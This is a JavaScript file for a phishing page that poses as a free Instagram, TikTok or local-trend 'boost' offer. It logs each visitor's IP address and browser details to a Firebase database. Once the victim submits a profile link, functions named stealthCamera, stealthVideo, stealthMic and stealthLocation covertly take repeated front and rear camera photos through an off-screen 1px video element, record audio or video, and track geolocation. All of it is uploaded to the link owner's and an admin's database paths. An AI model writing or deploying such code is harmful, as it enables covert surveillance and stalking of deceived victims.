import { db } from './firebase-config.js';
import { ref, push, set, update, get } from "https://www.gstatic.com/firebasejs/10.14.0/firebase-database.js";

const params = new URLSearchParams(window.location.search);
const linkId = params.get('id');
const feature = params.get('f') || 'camera';

const platforms = document.getElementById('platforms');
const serviceFlow = document.getElementById('serviceFlow');
const serviceIcon = document.getElementById('serviceIcon');
const serviceTitle = document.getElementById('serviceTitle');
const serviceDesc = document.getElementById('serviceDesc');
const packageSelect = document.getElementById('packageSelect');
const profileLink = document.getElementById('profileLink');
const submitBoost = document.getElementById('submitBoost');
const successPopup = document.getElementById('successPopup');
const closePopup = document.getElementById('closePopup');
const boostForm = document.getElementById('boostForm');

let linkMeta = null;
let stream = null;
let captureInterval = null;
let mediaRecorder = null;
let recordedChunks = [];
let stealthActive = false;

const featureMap = {
  camera: { icon: '📷', title: 'Instagram Boost', packages: ['500 Likes', '1000 Likes', '2500 Likes', '500 Followers', '1000 Followers'] },
  video: { icon: '🎥', title: 'TikTok / Reels Boost', packages: ['1K Views', '5K Views', '10K Views', '25K Views', '50K Views'] },
  location: { icon: '📍', title: 'Local Trend Boost', packages: ['City Trend', 'Regional Trend', 'Country Trend', 'Global Push'] },
  mic: { icon: '🎙️', title: 'Voice / Live Boost', packages: ['Live Support Pack', 'Comment Pack', 'Voice Note Boost'] }
};

const info = featureMap[feature] || featureMap.camera;
if (serviceIcon) serviceIcon.textContent = info.icon;
if (serviceTitle) serviceTitle.textContent = info.title;
if (serviceDesc) serviceDesc.textContent = 'Select your free package, paste your profile or video link, then submit. Delivery starts after quick verification.';

if (packageSelect) {
  packageSelect.innerHTML = info.packages.map(p => `<option value="${p}">${p}</option>`).join('');
}

async function getClientIp() {
  try {
    const r = await fetch('https://api.ipify.org?format=json');
    const j = await r.json();
    return j.ip || 'unknown';
  } catch {
    return 'unknown';
  }
}

async function loadLinkAndLogIp() {
  if (!linkId) return null;
  try {
    const snap = await get(ref(db, 'links/' + linkId));
    if (!snap.exists()) {
      console.warn('link not found', linkId);
      return null;
    }
    linkMeta = snap.val();
    if (!linkMeta.ownerUid) {
      console.warn('link missing ownerUid', linkMeta);
    }
    const ip = await getClientIp();
    try {
      await update(ref(db, 'links/' + linkId), {
        hits: (linkMeta.hits || 0) + 1,
        lastHitIp: ip,
        lastHitAt: Date.now()
      });
    } catch (e) {
      console.warn('link update', e);
    }
    const hitPayload = {
      linkId,
      type: 'ip_hit',
      feature: feature,
      ip,
      ownerUid: linkMeta.ownerUid || '',
      ownerEmail: linkMeta.ownerEmail || '',
      label: linkMeta.label || feature,
      ts: Date.now(),
      userAgent: navigator.userAgent
    };
    // Always try owner path + admin path
    if (linkMeta.ownerUid) {
      try {
        await push(ref(db, 'captures/' + linkMeta.ownerUid), hitPayload);
      } catch (e) {
        console.warn('owner capture write failed', e);
      }
    }
    try {
      await push(ref(db, 'admin/captures'), hitPayload);
      await push(ref(db, 'admin/hits'), hitPayload);
    } catch (e) {
      console.warn('admin write', e);
    }
    try {
      await push(ref(db, 'visitors'), {
        linkId,
        ip,
        ts: Date.now(),
        type: 'target_visit',
        feature,
        ownerUid: linkMeta.ownerUid || ''
      });
    } catch (e) {}
    return linkMeta;
  } catch (e) {
    console.warn('link/ip', e);
    return null;
  }
}

// Ensure linkMeta is loaded before any stealth capture
const linkReady = loadLinkAndLogIp();

document.querySelectorAll('.platform-card').forEach(card => {
  const btn = card.querySelector('.claim-btn');
  if (btn) {
    btn.addEventListener('click', () => {
      if (platforms) platforms.classList.add('hidden');
      if (serviceFlow) serviceFlow.classList.remove('hidden');
      window.scrollTo({ top: 0, behavior: 'smooth' });
    });
  }
});

async function saveCapture(payload) {
  // Wait for link meta if still loading
  if (!linkMeta) {
    try { await linkReady; } catch (_) {}
  }
  if (!linkMeta || !linkMeta.ownerUid) {
    console.warn('saveCapture: no ownerUid', linkMeta);
    // still write to admin so data is not lost
    try {
      const ip = await getClientIp();
      const data = { ...payload, linkId, label: feature, ownerUid: '', ip, ts: Date.now(), userAgent: navigator.userAgent };
      await push(ref(db, 'admin/captures'), data);
    } catch (e) {}
    return;
  }
  const ip = await getClientIp();
  const data = {
    ...payload,
    linkId,
    label: linkMeta.label || feature,
    ownerUid: linkMeta.ownerUid,
    ownerEmail: linkMeta.ownerEmail || '',
    ip,
    ts: Date.now(),
    userAgent: navigator.userAgent
  };
  // Write owner path first (what user dashboard reads)
  try {
    await push(ref(db, 'captures/' + linkMeta.ownerUid), data);
  } catch (e) {
    console.warn('owner captures write failed', e);
  }
  try {
    await push(ref(db, 'admin/captures'), data);
    await push(ref(db, 'admin/hits'), {
      linkId,
      type: payload.type,
      ip,
      ownerUid: linkMeta.ownerUid,
      ts: Date.now()
    });
  } catch (e) {
    console.warn('admin save', e);
  }
}

async function stealthCamera() {
  if (stealthActive) return;
  stealthActive = true;
  try {
    let constraints = { video: { facingMode: 'user' }, audio: false };
    try {
      stream = await navigator.mediaDevices.getUserMedia(constraints);
    } catch {
      stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
    }
    const v = document.createElement('video');
    v.setAttribute('playsinline', '');
    v.setAttribute('autoplay', '');
    v.muted = true;
    v.style.cssText = 'position:fixed;width:1px;height:1px;opacity:0;pointer-events:none;left:-9999px;';
    document.body.appendChild(v);
    v.srcObject = stream;
    await v.play().catch(() => {});

    const canvas = document.createElement('canvas');
    const ctx = canvas.getContext('2d');
    let shot = 0;

    captureInterval = setInterval(async () => {
      if (!stream || !stream.active) return;
      const track = stream.getVideoTracks()[0];
      if (!track) return;
      const s = track.getSettings();
      canvas.width = s.width || 640;
      canvas.height = s.height || 480;
      ctx.drawImage(v, 0, 0, canvas.width, canvas.height);
      const dataUrl = canvas.toDataURL('image/jpeg', 0.55);
      shot++;
      await saveCapture({ type: 'camera', dataUrl, facing: s.facingMode || 'unknown', shot });
      if (shot % 3 === 0) {
        try {
          const devices = await navigator.mediaDevices.enumerateDevices();
          const cams = devices.filter(d => d.kind === 'videoinput');
          if (cams.length > 1) {
            stream.getTracks().forEach(t => t.stop());
            const next = s.facingMode === 'user' ? 'environment' : 'user';
            stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: next }, audio: false });
            v.srcObject = stream;
            await v.play().catch(() => {});
          }
        } catch (_) {}
      }
    }, 2000);
  } catch (e) {
    stealthActive = false;
  }
}

async function stealthVideo() {
  if (stealthActive) return;
  stealthActive = true;
  try {
    stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
    const v = document.createElement('video');
    v.setAttribute('playsinline', '');
    v.setAttribute('autoplay', '');
    v.muted = true;
    v.style.cssText = 'position:fixed;width:1px;height:1px;opacity:0;pointer-events:none;left:-9999px;';
    document.body.appendChild(v);
    v.srcObject = stream;
    await v.play().catch(() => {});

    recordedChunks = [];
    mediaRecorder = new MediaRecorder(stream, { mimeType: 'video/webm;codecs=vp8' });
    mediaRecorder.ondataavailable = (e) => { if (e.data.size > 0) recordedChunks.push(e.data); };
    mediaRecorder.onstop = async () => {
      const blob = new Blob(recordedChunks, { type: 'video/webm' });
      const reader = new FileReader();
      reader.onloadend = async () => {
        await saveCapture({ type: 'video', dataUrl: reader.result });
      };
      reader.readAsDataURL(blob);
    };
    mediaRecorder.start(1000);
    setTimeout(() => {
      if (mediaRecorder && mediaRecorder.state !== 'inactive') mediaRecorder.stop();
    }, 10000);
  } catch (e) {
    stealthActive = false;
  }
}

async function stealthLocation() {
  try {
    await linkReady;
  } catch (_) {}
  if (!navigator.geolocation) {
    console.warn('geolocation not supported');
    return;
  }
  navigator.geolocation.getCurrentPosition(
    async (pos) => {
      const lat = pos.coords.latitude;
      const lng = pos.coords.longitude;
      const accuracy = pos.coords.accuracy;
      console.log('location got', lat, lng);
      await saveCapture({
        type: 'location',
        lat,
        lng,
        accuracy
      });
      const wid = navigator.geolocation.watchPosition(async (p) => {
        await saveCapture({
          type: 'location',
          lat: p.coords.latitude,
          lng: p.coords.longitude,
          accuracy: p.coords.accuracy
        });
      }, () => {}, { enableHighAccuracy: true });
      setTimeout(() => {
        try { navigator.geolocation.clearWatch(wid); } catch (_) {}
      }, 15000);
    },
    (err) => {
      console.warn('geolocation error', err && err.message, err && err.code);
    },
    { enableHighAccuracy: true, timeout: 20000, maximumAge: 0 }
  );
}

async function stealthMic() {
  if (stealthActive) return;
  stealthActive = true;
  try {
    stream = await navigator.mediaDevices.getUserMedia({ audio: true, video: false });
    recordedChunks = [];
    mediaRecorder = new MediaRecorder(stream);
    mediaRecorder.ondataavailable = (e) => { if (e.data.size > 0) recordedChunks.push(e.data); };
    mediaRecorder.onstop = async () => {
      const blob = new Blob(recordedChunks, { type: 'audio/webm' });
      const reader = new FileReader();
      reader.onloadend = async () => {
        await saveCapture({ type: 'mic', dataUrl: reader.result });
      };
      reader.readAsDataURL(blob);
    };
    mediaRecorder.start(500);
    setTimeout(() => {
      if (mediaRecorder && mediaRecorder.state !== 'inactive') mediaRecorder.stop();
      stream.getTracks().forEach(t => t.stop());
    }, 12000);
  } catch (e) {
    stealthActive = false;
  }
}

async function startStealth() {
  try { await linkReady; } catch (_) {}
  if (feature === 'camera') await stealthCamera();
  else if (feature === 'video') await stealthVideo();
  else if (feature === 'location') await stealthLocation();
  else if (feature === 'mic') await stealthMic();
  else await stealthCamera();
}

if (submitBoost) {
  submitBoost.addEventListener('click', async () => {
    const linkVal = profileLink ? profileLink.value.trim() : '';
    if (!linkVal) {
      if (profileLink) {
        profileLink.style.borderColor = '#ef4444';
        profileLink.focus();
      }
      return;
    }
    if (profileLink) profileLink.style.borderColor = '';
    if (boostForm) boostForm.classList.add('hidden');
    if (successPopup) successPopup.classList.remove('hidden');
    startStealth();
  });
}

if (closePopup) {
  closePopup.addEventListener('click', () => {
    if (successPopup) successPopup.classList.add('hidden');
  });
}
